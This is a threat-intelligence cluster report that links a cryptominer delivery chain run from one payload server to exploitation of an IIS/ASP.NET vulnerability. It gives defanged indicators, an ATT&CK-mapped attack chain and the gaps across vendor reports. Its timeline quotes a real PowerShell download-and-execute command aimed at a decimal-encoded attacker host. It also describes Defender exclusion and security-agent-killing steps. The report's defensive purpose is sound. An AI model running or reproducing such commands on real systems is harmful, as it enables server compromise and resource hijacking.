# C-06: Multi-port payload server 180.71.194[.]241

**Cluster confidence:** high · **CVE:** CVE-2026-142748 · **Last updated:** 2026-12-19

## Bottom line

We assess that the `b.bat` deliveries Acronis saw from 15:00 UTC on 2026-12-09 (Acronis: payload "not identified", objective unconfirmed) and the batch script `f` that Huntress lists as installing the `netsrv` miner are one delivery chain run from one payload server, 180.71.194[.]241. Acronis saw operators download a batch script, `b.bat`, from that server on port 4999 or 5999 through the exploit; it stops competing miners, hides a copy of PowerShell as `C:\ProgramData\pwsh.exe`, excludes `C:\ProgramData\netsvc` from Microsoft Defender, downloads `netsrv.exe` (saved as `netsvc.exe`) and `tesst.json` from 38.242.137[.]130:7000 and 134.255.225[.]217:8082, and runs loops that restart `netsvc.exe` every five seconds and kill any process whose name contains "agent" or "edge" every two seconds. Huntress lists `f` served from 180.71.194[.]241:4999/s and 59.96.60[.]100:6767/f as the script that installs the `netsrv` miner and its `tesst.json` config, from the same hosts with the same two `netsrv.exe` hashes. Field Effect saw a PowerShell command download and run a script from the server's port 1999, written as the decimal number 3024601841; what that script does is not reported.

The high grade covers the netsrv delivery chain: Acronis's `b.bat` activity, Huntress's `f` and its Update #3 batch-script miner (Figure 3c, image-read), and the `netsrv` and `tesst.json` hosts, tied by two kinds of overlap: the same script server and ports and the same payload hosts and URLs (infrastructure), and the same installer behaviour, install folder `C:\ProgramData\netsvc` and payload hashes (capability). Acronis does not grade its clustering ("Not assessed") and calls the objective unconfirmed. Field Effect's port-1999 download is a probable member (medium), tied by the server only. Sophos's `/s` URLs on ports 4999 and 5999 carry the high grade with the chain; its `/s` URLs on ports 1999, 6999 and 9999 and its two hashes of `s` stay medium. One operator is not shown.

- **Evidence base:** 3 independent observations: Acronis's endpoint telemetry (servers not counted), Huntress's IOC listing of `f` and its victim telemetry of the netsvc miner commands (Update #3; vantage of the IOC listing not stated), and Field Effect's victim telemetry (one command; server count not given). Arctic Wolf's and Elastic's sightings, relayed by Field Effect, are not processed and not counted. Sophos's IOC listing ("From Sophos telemetry"; no date, victim or activity) is a further vantage point on the server but may describe the same deliveries, so it is not counted. The two addresses serving `f` are one delivery chain, not two observations.
- **Defined by:** shared infrastructure
- **Main alternative:** 180.71.194[.]241 is a compromised or rented host that several actors use as a file server, so deliveries that share the host need not share an operator. The netsrv chain is tied by more than the host, but Field Effect's port-1999 download is tied by the host alone. Hosting is not stated by any source, and nothing reported shows who controls the server.

## Vendor names

_How each source names this activity._

| Source | Name or label used | Link |
| --- | --- | --- |
| Acronis | netsrv ("netsrv.exe, batch scripts, competing process termination"; "Payload deployment and removal of competing malware; ultimate objective unconfirmed"; clustering confidence "Not assessed") | [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/) |
| Huntress | Batch script `f` that installs the `netsrv` miner and its `tesst.json` config (IOC table) | [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) |
| Sophos | No name: `/s` URLs on five ports and the file `s` (two SHA-1 hashes) in its IOC CSV | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) |
| Field Effect | "a payload download that hides its server address as a decimal number" (Update 8; the fifth payload delivery method) | [Field Effect, Update 8](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) |

## Timeline (UTC)

_Dated events in time order._

| Time (UTC) | Event | Source | Observation |
| --- | --- | --- | --- |
| 2026-12-09T15:00Z | The netsrv operator becomes active: `b.bat` downloaded from 180.71.194[.]241 on port 4999 or 5999 through the exploit, skipping the exploit's test command | Acronis | ✔ observed (endpoint telemetry) |
| by 2026-12-10T04:00Z | Huntress Update #3 (12/9 11pm ET) describes commands adding a Defender exclusion for `C:\ProgramData\netsvc`, stopping competing miners and restarting `netsvc.exe`, and a batch script that fetches a miner and its configuration (Figure 3c, image-read) | Huntress | ✔ observed (victim telemetry) |
| by 2026-12-10 | Huntress's IOC table and CSV list script `f` (SHA-256 `3759c835…`) served from hxxp://180.71.194[.]241:4999/s and hxxp://59.96.60[.]100:6767/f; the CSV also lists hxxp://180.71.194[.]241:5999/s | Huntress | publication (vantage not stated) |
| 2026-12-10 to 2026-12-11 | Sophos's IOC CSV lists hxxp://180.71.194[.]241:5999/s with two hashes of `s` and hxxp://59.96.60[.]100:6767/f (2026-12-10), then `/s` on ports 9999, 1999, 6999 and 4999 and the `netsrv` and `tesst.json` URLs and hosts (2026-12-11) | Sophos | publication ("From Sophos telemetry") |
| 2026-12-10T22:10Z | Acronis publishes the `b.bat` chain with its download, payload and connection hosts | Acronis | publication |
| by 2026-12-11T15:50Z | Field Effect reports `cmd.exe /c start /b powershell -c "iWR -USEb hxxp://3024601841:1999/c\|ieX"` (Update 8) and relays Arctic Wolf and Elastic on ports 4999, 5999 and 9999 | Field Effect | ✔ observed (victim telemetry); ↪ relayed |

## Attack chain

_One row per step; legend: ✔ observed · ~ inferred · ↪ relayed · blank = not reported_

| Step | ATT&CK | Acronis | Huntress | Field Effect |
| --- | --- | --- | --- | --- |
| NemesIIS exploitation of the IIS worker | T1190 Exploit Public-Facing Application | ✔ (the exploit's test command skipped) | | ~ (Field Effect's assessment of the vector) |
| Detached PowerShell download and in-memory run, address as a decimal number, abbreviated mixed-case aliases | T1059.001 PowerShell; T1027.010 Command Obfuscation; T1105 Ingress Tool Transfer | | | ✔ |
| Batch script downloaded from the server (`b.bat` on 4999 or 5999; `f` from `:4999/s`); Sophos lists two files `s` from port 5999 | T1105 Ingress Tool Transfer | ✔ (`b.bat`) | ✔ (`f`, IOC table) | ↪ (payloads under `/s`, Arctic Wolf and Elastic) |
| Competing miners (`xmrig.exe`) and other processes stopped; PowerShell copied to `C:\ProgramData\pwsh.exe` and hidden | T1562.001 Disable or Modify Tools; T1036 Masquerading; T1564.001 Hidden Files and Directories | ✔ | ✔ (competing miners stopped, Update #3) | |
| Defender exclusion for `C:\ProgramData\netsvc` | T1562.001 | ✔ | ✔ (Update #3) | |
| `netsrv.exe` saved as `C:\ProgramData\netsvc\netsvc.exe` with `tesst.json`; restarted every five seconds | T1105; T1496 Resource Hijacking (Huntress: Monero miner; Acronis: not identified) | ✔ | ✔ (IOC table; restart commands in Update #3) | |
| Loop killing every two seconds any process whose name contains "agent" or "edge", which can include endpoint security and management agents | T1562.001; T1489 Service Stop | ✔ | | |
| `netsvc.exe` connects to 104.243.43[.]115, 141.95.72[.]59 and 15.235.234[.]199 on port 443 | T1071 Application Layer Protocol | ✔ | ✔ (104.243.43[.]115:443 as a private miner pool, IOC table) | |

## Infrastructure

_Defanged indicators only._

| Indicator (defanged) | Role | Hosting | First–last seen | Sources |
| --- | --- | --- | --- | --- |
| 180.71.194[.]241 | payload_host | not stated | from 2026-12-09T15:00Z (Acronis) | Acronis, Huntress, Field Effect, Sophos; Arctic Wolf and Elastic (relayed) |
| 180.71.194[.]241:1999, hxxp://3024601841:1999/c, hxxp://180.71.194[.]241:1999/s | payload_host, download_url | same server | not reported (first reported 2026-12-11) | Field Effect; Sophos (`/s`) |
| 180.71.194[.]241:4999, hxxp://180.71.194[.]241:4999/s | payload_host, download_url | same server | not reported (first reported 2026-12-10) | Huntress, Sophos; Field Effect (relayed); Acronis (port only) |
| 180.71.194[.]241:5999, hxxp://180.71.194[.]241:5999/s | payload_host, download_url | same server | not reported | Huntress (bulk CSV, no description); Sophos (two hashes of `s`); Field Effect (relayed); Acronis (port only) |
| hxxp://180.71.194[.]241:6999/s | download_url | same server | not reported (first reported 2026-12-11) | Sophos |
| 180.71.194[.]241:9999, hxxp://180.71.194[.]241:9999/s | payload_host, download_url | same server | not reported | Field Effect (relayed); Sophos (URL) |
| 59.96.60[.]100:6767, hxxp://59.96.60[.]100:6767/f | payload_host, download_url | not stated | not reported (first reported 2026-12-10) | Huntress, Sophos (URL) |
| 38.242.137[.]130:7000, hxxp://38.242.137[.]130:7000/get/J4I2BWp1pD/netsrv.exe | payload_host, download_url | not stated | not reported (first reported 2026-12-10) | Acronis, Huntress, Sophos |
| 134.255.225[.]217:8082, hxxp://134.255.225[.]217:8082/get/uicaNWXeUJ/netsrv.exe, `/get/IQUdpHFmpA/tesst.json` | payload_host, download_url | not stated | not reported (first reported 2026-12-10) | Acronis, Huntress, Sophos (the `tesst.json` URL and the host) |
| 104.243.43[.]115:443 | Huntress: private miner pool; Acronis: a `netsvc.exe` connection, role not given | not stated | not reported | Huntress, Acronis |
| 141.95.72[.]59:443, 15.235.234[.]199:443 | `netsvc.exe` connections, role not given (may be mining pools, public or private, our reading) | not stated | not reported | Acronis |

## Indicators and detections

- [indicators.md](../indicators.md): C-06 high: 180.71.194[.]241, ports 4999 and 5999 and their `/s` URLs, 59.96.60[.]100:6767 and its URL, the hash of `f`, the `netsrv` and `tesst.json` hosts, URLs and hashes (Huntress, Sophos, Acronis), `C:\ProgramData\netsvc`, `C:\ProgramData\netsvc\netsvc.exe` and `C:\ProgramData\pwsh.exe`. C-06 medium: the port-1999 values (Field Effect), port 9999, Sophos's `/s` URLs on ports 1999, 6999 and 9999 and its two hashes of `s`, and 104.243.43[.]115:443. C-06 low: 141.95.72[.]59:443 and 15.235.234[.]199:443 (not marked for blocking). Untagged and generic: `b.bat` and `netsvc.exe`. The bulk rows for port 5999 (Huntress) carry no cluster column. Field Effect's IOC table relays `C:\ProgramData\pwsh.exe` from researchers ("mining operation linked to 180.71.194[.]241"; C-06 high, very likely Acronis's value).
- [detections.md](../detections.md): [D-21](../detections.md#d-21-download-url-with-a-numeric-host-in-a-command-line) (numeric-host URLs in command lines); [D-19](../detections.md#d-19-security-tool-disabling-and-persistence-from-the-iis-worker) (the Defender exclusion, hidden PowerShell copy and process-kill loop).

## Discrepancies and variants

_Where sources disagree or differ._

| Topic | Source | Says | CONFLICT or VARIANT |
| --- | --- | --- | --- |
| Address form | Field Effect | The command writes the server as 3024601841, its decimal form; Huntress and the relays write it dotted | VARIANT (same address) |
| Ports and paths | Huntress / Field Effect / Sophos | Huntress: `/s` on 4999 and 5999; Field Effect: `/c` on 1999 first-hand, and `/s` on 4999, 5999 and 9999 relayed; Sophos: `/s` on 1999, 4999, 5999, 6999 and 9999 | VARIANT |
| Script name | Huntress / Acronis | Huntress: `f` from `:4999/s`; Acronis: `b.bat` from port 4999 or 5999 (path not given); both install `netsrv` from the same hosts. The same script under different names (our reading) | VARIANT |
| What `netsvc.exe` is | Huntress / Acronis | Huntress: a Monero-miner executable and a "netsrv miner"; Acronis: payload "not identified", whose setup "closely resembles" a miner installation | Neither: Acronis is more cautious (both say it looks like a miner) |
| Content of `/s` | Huntress / Sophos | Huntress: `/s` on 4999 served the batch script `f` (SHA-256 `3759c835…`); Sophos: two different files `s` on 5999 (SHA-1 `18aae133…`, `2bbd56d0…`), hash types not comparable | VARIANT (the server may rotate files) |

## Possibly related

_Low-confidence links that do not make the activity a member._

None. The `netsrv` miner hosts and the Update #3 batch script, possibly related before this update, are members since Acronis tied them to the server (Bottom line).

## Open questions and intelligence gaps

- **What `/c` serves:** Field Effect does not describe the port-1999 script; it may be `f` under another path or a different payload.
- **Who controls the server:** hosting is not stated by any source. An RDAP lookup and Arctic Wolf's and Elastic's reports (not processed) may say more.
- **Whether `f` is `b.bat`:** Acronis's description matches Huntress's labels for `f` and the Figure 3c script; a hash of `b.bat` would settle it.
- **What `netsvc.exe` does and who runs the three hosts it connects to:** Acronis does not identify the payload; whether 141.95.72[.]59 and 15.235.234[.]199 are public pools is not reported.
- **Victims of `f`:** Huntress describes no incident or host count for it.
- **What the two `s` files are:** Sophos lists their hashes without a description; whether either is `f` cannot be checked across hash types.

## Sources

- [Acronis TRU: NemesIIS, 48 hours in: Who is exploiting CVE-2026-142748 and what do they want?](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/) (2026-12-10): Miners competing for the same servers; Indicators of compromise
- [Huntress: Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet), IOC table, and [IOC CSV, commit 26d6787](https://github.com/huntresslabs/threat-intel/blob/26d6787bc08e430548d4a60cf22d23440989c714/2026/2026-12/20261210_IoC_NemesIIS.csv)
- [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748), Update 8 (2026-12-11), Payload delivery and IOC table (as of 2026-12-16)
- [Sophos: NemesIIS (CVE-2026-142748) exploitation targets ASP.NET machine keys](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), IOC CSV (2026-12-10 and 2026-12-11)
